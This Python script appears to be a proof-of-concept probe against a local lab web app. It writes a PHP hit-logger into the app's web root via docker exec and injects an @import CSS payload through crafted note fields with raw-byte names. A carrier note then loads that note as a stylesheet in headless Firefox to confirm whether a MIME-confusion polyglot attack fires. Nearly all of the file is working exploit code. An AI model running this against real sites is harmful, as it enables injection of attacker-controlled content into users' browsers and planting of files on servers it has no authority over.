#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import shlex
import struct
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"
LOG_PATH = "/tmp/folio-drops/codex08_csspoly_hits.log"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    request = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run(["docker", "exec", CONTAINER, "bash", "-lc", script], text=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=timeout)


def install_logger() -> None:
    php = r"""<?php
$line = ($_SERVER['REQUEST_METHOD'] ?? '?') . " " . ($_SERVER['REQUEST_URI'] ?? '?') . "\n";
file_put_contents('/tmp/folio-drops/codex08_csspoly_hits.log', $line, FILE_APPEND);
header('Content-Type: text/css; charset=utf-8');
echo 'body{outline:1px solid transparent}';
"""
    cmd = "cat > /var/www/html/public/codex08_csspoly_hit.php <<'EOF_P26'\n" + php + "\nEOF_P26\n: > " + shlex.quote(LOG_PATH) + "\nchown www-data:www-data " + shlex.quote(LOG_PATH)
    p = docker_exec(cmd)
    if p.returncode != 0:
        raise RuntimeError(p.stderr)


def read_hits() -> list[str]:
    p = docker_exec("cat " + shlex.quote(LOG_PATH) + " || true")
    return [line for line in p.stdout.splitlines() if line.strip()]


def create_note(name: bytes, memo: bytes, slot: str, carry: str = "") -> str:
    body = b"&".join([
        b"name=" + urllib.parse.quote_from_bytes(name).encode(),
        b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
        b"slot=" + urllib.parse.quote(slot).encode(),
    ])
    status, headers, _body = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed {slot}: {status} {loc}")
    if carry:
        loc += "&" + urllib.parse.urlencode({"carry": carry})
    return loc


def raw_name() -> bytes:
    return b"''''" + struct.pack("<H", 0x1800)


def run_firefox(path: str, timeout: int = 10) -> dict:
    url = "http://127.0.0.1:8080" + path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex08-csspoly.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex08_csspoly.png {shlex.quote(url)} \
  >/tmp/codex08_csspoly.out 2>/tmp/codex08_csspoly.err || true
sleep 1
cat /tmp/codex08_csspoly.out /tmp/codex08_csspoly.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 6)
    return {"returncode": p.returncode, "stdout_tail": p.stdout[-1000:], "stderr_tail": p.stderr[-1000:]}


def main() -> int:
    install_logger()
    css_payload = '@import url("/codex08_csspoly_hit.php?case=view-as-css"); body{background-image:url("/codex08_csspoly_hit.php?case=css-url")}'
    css_note = create_note(raw_name(), b"", "csspoly-source", css_payload)
    carrier_markup = f'<link rel="stylesheet" href="{css_note}">'
    carrier = create_note(raw_name(), b"", "csspoly-carrier", carrier_markup)
    status, headers, body = req(css_note)
    direct = {
        "status": status,
        "content_type": headers.get("Content-Type", ""),
        "xcto": headers.get("X-Content-Type-Options", ""),
        "csp": headers.get("Content-Security-Policy", ""),
        "body_prefix": body.decode("utf-8", "replace")[:500],
    }
    ff = run_firefox(carrier)
    hits = read_hits()
    report = {"base": BASE, "css_note": css_note, "carrier": carrier, "direct_css_response": direct, "firefox": ff, "hits": hits}
    (ROOT / "26_stylesheet_mime_polyglot_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = [
        "# stylesheet mime polyglot probe",
        f"base={BASE}",
        f"css_note={css_note}",
        f"content_type={direct['content_type']!r} xcto={direct['xcto']!r}",
        f"hits={hits}",
    ]
    (ROOT / "26_stylesheet_mime_polyglot_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
